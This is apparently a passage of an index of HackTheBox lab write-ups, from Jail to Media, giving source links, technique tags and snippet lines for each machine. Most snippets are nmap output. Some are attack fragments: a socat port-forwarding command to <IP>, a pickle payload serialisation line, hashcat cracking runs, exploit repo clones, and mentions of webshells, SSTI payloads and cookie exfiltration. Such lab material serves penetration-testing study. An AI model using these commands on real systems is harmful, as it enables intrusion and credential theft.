  - `-A authfile smbclient/mount.cifs-style authentication file. See smbclient man page's -A option.`
  - `this CVE-2023-32315 exploit repo`

## Jail
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/23/htb-jail.html
- Techniques indexées : centos, nfs, feroxbuster, bof, source-code, gdb, peda, pwntools
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-16 19:28 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-16 20:03 UTC`
  - `, which means that data execution prevention (DEP) is disabled, and if I can overflow a buffer, I can write shellcode directly to the stack.`
  - `The payload is 28 As to do the overflow, putting the address of`
  - `I’ll get a more solid shell by writing an SSH key as frank and connecting over SSH:`
  - `/opt/hashcat-6.2.5/hashcat.bin`
  - `/opt/hashcat-6.2.5/hashcat.bin keys.rar.hash2 frank-passwords`
  - `finds six open TCP ports, SSH (22), HTTP (80), RPC (111), NFS (2049), mountd (20048), and an unknown service on 7411:`

## Jarmis
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/09/27/htb-jarmis.html
- Techniques indexées : ja3, ja3s, jarm, tls, vhosts, ncat, feroxbuster, fastapi
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-22 15:46 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-22 15:48 EDT`
  - `be set the the Gopher url that I want to send, but I’d rather troubleshoot in Python, as that’s just easier for me, so I’ll have MSF (or`
  - `It’s this forgiving that allows attackers to exploit the SSRF with`
  - `Looking at the format of a JARM fingerprint, it is a fuzzy hash:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for jarmis.htb (<IP>)`

## Jarvis
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/11/09/htb-jarvis.html
- Techniques indexées : waf, gobuster, sqli, injection, sqlmap, phpmyadmin, cve-2018-12613, python
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-27 14:53 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-27 14:54 EDT`
  - `I can work through this Injection manually. I’ll start by checking for a UNION injection. I’ll set`
  - `. It’s a local file include (LFI) that allows for remote code execution (RCE).`
  - `sqlmap identified the following injection point(s) with a total of 72 HTTP(s) requests:`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `Jarvis provide three steps that were all relatively basic. First, there’s an SQL injection with a WAF that breaks`
  - `shows ssh (22) and two http ports (80 and 64999):`

## Jeeves
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/14/htb-jeeves.html
- Techniques indexées : windows, feroxbuster, gobuster, jetty, jenkins, keepass, kpcli, hashcat
  - `/opt/hashcat-6.2.5/hashcat.bin CEH.kdbx.hash /usr/share/wordlists/rockyou.txt`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-12 21:44 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-12 21:45 UTC`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `LM Hash:NT Hash`
  - `of hashes for known passwords. It finds the empty LM hash, but doesn’t have anything for the NT hash:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Jerry
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/11/17/htb-jerry.html
- Techniques indexées : tomcat, war, msfvenom, java-jar, jsp, oscp-like-v2, oscp-like-v1
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-30 21:39 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-30 21:40 EDT`
  - `Now upload through the manager application, and then curl the page at`
  - `Check the OS for “windows”. Because it will be there, create an array of strings one long. Set the only entry to the string path to the exe. Pass that array of strings to`
  - `Nmap shows only 8080 open, running Tomcat:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.64 seconds`
  - `nmap/initial <IP>`

## Jewel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/13/htb-jewel.html
- Techniques indexées : gitweb, git, ruby, rails, gemfile, cve-2020-8164, cve-2020-8165, irb
  - `git clone https://github.com/masahiro331/CVE-2020-8165.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-05 16:03 EST`
  - `found three open TCP ports, SSH (22) and two HTTP (8000 and 8080):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.48 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Job
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/26/htb-job.html
- Techniques indexées : vulnlab, windows, netexec, smtp, phishing, libreoffice, feroxbuster, macros
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-22 12:05 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-22 12:06 UTC`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.38 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 57.30 seconds`
  - `netexec smb <IP>`

## JobTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html
- Techniques indexées : vulnlab, windows, iis, hmailserver, swaks, macro, vba, phishing
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-23 13:39 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-23 13:41 UTC`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 127`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.37 seconds`
  - `22/tcp open ssh OpenSSH for_Windows_9.5 (protocol 2.0)`

## Joker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/13/htb-joker.html
- Techniques indexées : udp, tftp, squid, http-proxy, foxyproxy, hashcat, penglab, gobuster
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-02 15:27 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-02 15:28 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-04 07:21 EDT`
  - `Figuring it could be some bug in how Python is doing it, I tried a Bash shell with Python’s`
  - `found two open TCP ports, SSH (22) and HTTP Proxy (3128):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Json
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/02/15/htb-json.html
- Techniques indexées : commando, deserialization, dotnet, javascript, deobfuscation, jsnice, gobuster, oauth
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-09-29 23:51 GMT Daylight Time`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-09-29 23:43 GMT Daylight Time`
  - `That cookie is just some base64 encoded json with information about the account:`
  - `to Repeater in Burp, and replaced the Bearer header with the base64 encoded output from`
  - `I tried to break that hash, but failed. I’ll look at the hash in`
  - `Unfortunately, both are base64 encoded, but both decode to non-ASCII strings.`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 22.05 seconds`

## Jupiter
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/10/21/htb-jupiter.html
- Techniques indexées : ffuf, feroxbuster, grafana, postgresql, cve-2019-9193, burp, burp-repeater, pspy
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-08-31 15:29 EDT`
  - `to look for any crons. I’ll serve it with a Python webserver on my host, and upload it with`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.46 seconds`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Keeper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/02/10/htb-keeper.html
- Techniques indexées : request-tracker, default-creds, keepass, cve-2022-32784, dotnet, dotnet-linux, docker, chatgpt
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-04 00:47 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-04 00:48 EST`
  - `Running the exploit (going into the exploit directory and running`
  - `Exploit with Python`
  - `Since the release of Keeper, many Python versions of this exploit have come out. I had a hard time finding one that worked as nicely as the DotNet version. For example,`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Knife
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/08/28/htb-knife.html
- Techniques indexées : php-backdoor, feroxbuster, php-8.1.0-dev, sudo, knife, gtfobins, vim, oscp-like-v2
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-22 15:11 EDT`
  - `Today, three months after release, it fills the first page, including links from exploit-db and packetstrom with exploit scripts.`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 11.25 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Kotarak
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/19/htb-kotarak.html
- Techniques indexées : tomcat, feroxbuster, ssrf, msfvenom, war, container, lxc, ntds
  - `CVE-2016-4971 is a neat exploit against Wget version < 1.18 that abuses has`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-13 17:11 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-13 17:12 EDT`
  - `This means if I can find an LFI, I can get RCE through the PHPInfo page like I showed in`
  - `Serving wget exploit on port 80...`
  - `found four open TCP ports, SSH (22), HTTP Tomcat (8080), Tomcat AJP (8009), and HTTP Apache (60000):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Kryptos
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/09/21/htb-kryptos.html
- Techniques indexées : gobuster, php, burp, mysql, wireshark, hashcat, rc4, crypto
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-28 15:21 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-20 15:54 EDT`
  - `With the service started and Burp adding my injection, I submitted username admin password admin, and watched Wireshark. I got back this:`
  - `With Wireshark open and Burp still modifying my payload, I’ll submit my login again. I see the server send the salts:`
  - `I’ve packaged this exploit into a python script that I will show, and then walk through. Here’s the full code:`
  - `shows two open ports, http (80) and ssh (22):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Laboratory
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/04/17/htb-laboratory.html
- Techniques indexées : gitlab, vhosts, gobuster, searchsploit, cve-2020-10977, deserialization, hackerone, docker
  - `system("chmod 700 /usr/bin/docker"chmod: changing permissions of '/usr/bin/docker': Operation not permitted`
  - `system("chmod 660 /var/run/docker.sock"chmod: changing permissions of '/var/run/docker.sock': Operation not permitted`
  - `uid=998(git) gid=998(git) groups=998(git)`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-02 15:07 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-02 15:08 EST`
  - `To exploit this vulnerability (CVE-2020-10977), I’ll need to create two projects:`
  - `and create an issue with markdown language image reference where the image is a directory traversal payload pointing to the file I want:`
  - `python cve_2020_10977.py https://git.laboratory.htb 0xdf 0xdf0xdf`

## LaCasaDePapel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/07/27/htb-lacasadepapel.html
- Techniques indexées : vsftpd, searchsploit, python, psy, php, php-disable-functions, certificate, client-certificate
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-01 16:13 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-01 16:14 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-01 16:16 EDT`
  - `buffer Show (or clear) the contents of the code input buffer. Aliases: buf`
  - `shows four ports open, ftp (21), ssh (22), http (80), and https (443):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 22.05 seconds`

## Lame
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/07/htb-lame.html
- Techniques indexées : ftp, vsftpd, samba, searchsploit, exploit, metasploit, oscp-like-v1
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-28 07:16 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-28 07:17 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-28 07:19 EST`
  - `Samba 3.0.27a - 'send_mailslot()' Remote Buffer Overflow | exploits/linux/dos/4732.c`
  - `Samba 3.0.29 (Client) - 'receive_smb_raw()' Buffer Overflow (PoC) | exploits/multiple/dos/5712.pl`
  - `Samba 3.0.4 - SWAT Authorisation Buffer Overflow | exploits/linux/remote/364.pl`
  - `with a Python POC for the exploit. I can get a shell easily, by following the “install” instructions and then running the script:`
  - `Lame distcc + Privesc`

## Lantern
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/11/30/htb-lantern.html
- Techniques indexées : python, flask, dotnet, blazor, blazor-traffic-processor, feroxbuster, ssrf, skipper-proxy
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-21 11:10 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-21 11:11 EDT`
  - `directory for resumes using the main site. I would like to be able to upload outside those directories. The source code for the resume upload doesn’t show anything to target:`
  - `It removes backslash, but does no other form of input sanitization. That suggests that if I can get a directory traversal payload to this function, it will write anywhere.`
  - `with a traversal string. Then I’ll modify that and switch BTP to serialize mode:`
  - `There’s also an SSH keypair I can grab to get SSH access as tomas.`
  - `Then seems to come the buffer. It’s not clear why the buffer is always much longer than the return value (bytes written).`
  - `finds three open TCP ports, SSH (22) and two HTTP (80, 3000):`

## Laser
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/12/19/htb-laser.html
- Techniques indexées : ubuntu, jetdirect, pret, printer, crypto, python, proto3, grpc
  - `'chmod +x /tmp/socat; service ssh stop; /tmp/socat tcp-listen:22,reuseaddr,fork tcp:<IP>:22'`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-09-09 15:25 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-09-09 15:28 EDT`
  - `The file is a long, single ASCII line that looks base64-encoded wrapped in a Python-like byte string (`
  - `Python module to generate Python files that I can import into my client that will handle the specific methods from the`
  - `trying to read what is clearly the serialized payload. The server is expecting a string. I tried to make it unicode, but didn’t have much luck. Eventually I tried base64:`
  - `payload_ser = base64.b64encode(pickle.dumps(payload))`
  - `Solr Exploit - CVE-2019-17558`

## Late
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/07/30/htb-late.html
- Techniques indexées : ocr, flask, kolourpaint, tesseract, burp-repeater, ssti, jinja2, payloadsallthethings
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-07-25 15:49 UTC`
  - `. To test for server-side template injection (SSTI), I’ll send the following image:`
  - `Exploit SSTI`
  - `. It recommends the following three payloads to turn SSTI into RCE:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.83 seconds`

## Lazy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/29/htb-lazy.html
- Techniques indexées : ubuntu, php, gobuster, cookies, python, crypto, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-28 10:34 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-28 14:27 EDT`
  - `cookie looks like base64-encoded data, but it doesn’t decode to ASCII:`
  - `It outputs a new cookie. I’ll go into Firefox Dev tools, Storage, Cookies, and update my cookie:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.33 seconds`

## legacy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/02/21/htb-legacy.html
- Techniques indexées : windows, ms08-067, ms17-010, smb, msfvenom, xp, oscp-like-v1
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-18 20:30 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-18 20:34 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-19 13:37 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-19 13:27 EST`
  - `$ This version requires the Python Impacket library version to 0_9_17 or newer.`
  - `$ git clone --branch impacket_0_9_17 --single-branch https://github.com/CoreSecurity/impacket/`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`

## Lightweight
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/05/11/htb-lightweight.html
- Techniques indexées : php, linux, centos, ssh, fail2ban, ldap, tcpdump, wireshark
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-11 09:49 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-11 10:19 EST`
  - `openssl /usr/bin/openssl tcpdump /usr/sbin/tcpdump`
  - `getcap openssl /usr/bin/openssl`
  - `reveals three services, ssh (22), http (80), and ldap (389):`
  - `nmap/alltcpscripts <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 7.4 (protocol 2.0)`

## LinkVortex
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/04/12/htb-linkvortex.html
- Techniques indexées : subdomain, ffuf, ghost, git, git-dumper, apache, feroxbuster, cve-2023-40028
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-07 13:17 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-07 13:18 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-07 14:59 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-07 15:04 UTC`
  - `netexec ssh linkvortex.htb`
  - `A-->F(<a href="#exploit-check_content">Exploit\n$CHECK_CONTENT</a>)`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Lock
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/21/htb-lock.html
- Techniques indexées : vulnlab, windows, feroxbuster, gitea, gitea-api, swagger, webshell, mremoteng
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-15 20:23 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-15 20:24 UTC`
  - `"git": "http://localhost:3000/api/v1/repos/ellen.freeman/website/git/blobs/69e5754e65607d08739dd57d2c70f378d8d051c1",`
  - `git clone http://43ce39bb0bd6bc489284f2905f033ca467a6362f@<IP>:3000/ellen.freeman/website.git`
  - `Upload Webshell`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.50 seconds`
  - `Nmap scan report for <IP>`

## LogForge
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/12/29/htb-logforge.html
- Techniques indexées : uhc, jsp, jsessionid, tomcat, feroxbuster, apache-tomcat-parse, burp, burp-repeater
  - `/opt/JNDI-Exploit-Kit/JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-12-21 07:59 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-12-21 08:00 EST`
  - `Typically with access to this panel, I can upload a malicious WAR file and get execution. I’ll create a payload with`
  - `. So I’ll get a shell in two steps (more in the next section). One payload will upload the reverse shell to`
  - `I’ll host this payload with JNDI-Exploit-Kit, and trigger, and get a shell:`
  - `-E exploit.txt -d `ls -al exploit.txt | awk '{print $5}'``
  - `found two open TCP ports, SSH (22) and HTTP (80):`

## Love
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/08/07/htb-love.html
- Techniques indexées : vhosts, voting-system, searchsploit, feroxbuster, ssrf, burp, webshell, upload
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-20 17:38 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-20 17:44 EDT`
  - `Voting System 1.0 - File Upload RCE (Authenti | php/webapps/49445.py`
  - `Having identified an authenticated RCE exploit in Voting System earlier in searchsploit, and now creds, ‘ll give that a try.`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 152.37 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Luanne
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/03/27/htb-luanne.html
- Techniques indexées : netbsd, supervisor-process-manager, default-creds, http-basic-auth, burp, feroxbuster, api, lua
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-25 11:33 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-25 11:35 EDT`
  - `found three open TCP ports, SSH (22), HTTP (80), and Medisa httpd / Supervisor process manager (9001):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 71.24 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Luke
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/09/14/htb-luke.html
- Techniques indexées : gobuster, credentials, api, nodejs, jwt, wfuzz, ajenti, hydra
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-28 04:58 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-28 04:59 EDT`
  - `requires a token, giving the same message as the root. One attack against JWTs is to provide a token with alg none, and see if the server accepts it. It does not here. I used`
  - `shows several ports, ftp (21), ssh (22), and three http (80, 3000, and 8000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 67.01 seconds`
  - `22/tcp open ssh?`

## LustrousTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/31/htb-lustroustwo.html
- Techniques indexées : vulnlab, netexec, windows, iis, kerberos-web-auth, feroxbuster, kerbrute, password-spray
  - `git+https://github.com/dirkjanm/BloodHound.py.git@bloodhound-ce`
  - `I’ll start the BloodHound CE Docker and upload this data. I’ll mark thomas.myers as owned, but nothing interesting jumps out from here.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-25 13:05 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-25 13:06 UTC`
  - `Installed 1 executable: bloodhound-ce-python`
  - `INFO: BloodHound.py for BloodHound Community Edition`
  - `/opt/Responder/Responder.py`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`

## Magic
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/22/htb-magic.html
- Techniques indexées : sqli, injection, upload, filter, gobuster, webshell, php, mysqldump
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-18 15:01 EDT`
  - `If I try to upload a PHP webshell named`
  - `Upload PHP Webshell`
  - `shows only two TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.79 seconds`

## MagicGardens
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/02/08/htb-magicgardens.html
- Techniques indexées : docker-registry, django, feroxbuster, python, flask, qrcode, qrcode-xss, xss
  - `, a 40 byte buffer. That seems very vulnerable to a buffer overflow. If I run the server with a longer filename, it starts up like normal:`
  - `finds four open TCP ports, SSH (22), HTTP (80), something maybe DNS related on 1337, and Docker Registry (5000). SMTP (25) is filtered as well.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-01 14:25 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-01 14:31 EST`
  - `curl: (35) OpenSSL/3.0.13: error:0A00010B:SSL routines::wrong version number`
  - `That means I can exfil morty’s cookie. I’ll write a POC to write a script tag and have it exfil the cookie through an image tag:`
  - `Under Users –> morty it shows an obfuscated hash for their <REDACTED> “Store users”, morty is also there, this time with a full hash:`
  - `hashcat morty.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`

## Mailing
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/09/07/htb-mailing.html
- Techniques indexées : ffuf, feroxbuster, file-read, directory-traversal, lfi, hmailserver, crackstation, cve-2024-21413
  - `python /opt/CVE-2023-2255/CVE-2023-2255.py`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-13 09:28 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-13 09:30 EDT`
  - `Python 3.12.3 (main, Jul 31 2024, 17:43:48) [GCC 13.2.0] on linux`
  - `git clone https://github.com/xaitax/CVE-2024-21413-Microsoft-Outlook-Remote-Code-Execution-Vulnerability`
  - `python CVE-2024-21413.py`
  - `/opt/Responder/Responder.py`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`

## Mailroom
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/08/19/htb-mailroom.html
- Techniques indexées : ubuntu, debian, feroxbuster, wfuzz, gitea, subdomain, execute-after-redirect, xss
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-19 16:02 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-19 16:03 EDT`
  - `I know the email “0xdf@mailroom.htb” isn’t in the DB, as the injection above worked. If I update the payload to only inject on the password with that email, it returns the`
  - `option with SSH to create a SOCKS proxy through the SSH session as tristan. From a clean session that looks like:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.95 seconds`

## Manage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/29/htb-manage.html
- Techniques indexées : vulnlab, ubuntu, tomcat, feroxbuster, java-rmi, java-jmx, remote-management-guesser, beanshooter
  - `# "sudo scp" or "sudo rsync" should be able to use your SSH agent.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-24 19:46 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-24 19:47 UTC`
  - `ubuntu/jammy-updates https://git.launchpad.net/ubuntu/+source/sudo`
  - `git clone https://git.launchpad.net/ubuntu/+source/base-passwd`
  - `finds five open TCP ports, SSH (22), HTTP (8080), and three unknown potentially Java-related ports:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`

## Manager
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/03/16/htb-manager.html
- Techniques indexées : windows, ffuf, iis, feroxbuster, netexec, lookupsid, rid-cycle, ldapsearch
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-03-12 19:24 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-03-12 19:32 EDT`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.72 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 187.96 seconds`
  - `netexec smb <IP>`

## Mango
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/18/htb-mango.html
- Techniques indexées : certificate, vhosts, wfuzz, nosql, mongo, injection, nosql-injection, python
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-10-26 15:16 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-10-26 15:20 EDT`
  - `I tend to think about interacting with Mongo from Python. A statement in Python might use the following to search the`
  - `and that root could SSH. So I wrote my SSH key into root’s`
  - `shows three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Mantis
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/03/htb-mantis.html
- Techniques indexées : smbmap, smbclient, rcpclient, kerbrute, orchard-cms, gobuster, mssql, mssqlclient
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-29 07:00 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-29 07:02 EDT`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.46 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `53/tcp open domain Microsoft DNS 6.1.7601 (1DB15CD4) (Windows Server 2008 R2 SP1)`
  - `445/tcp open microsoft-ds Windows Server 2008 R2 Standard 7601 Service Pack 1 microsoft-ds (workgroup: HTB)`

## Media
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/04/htb-media.html
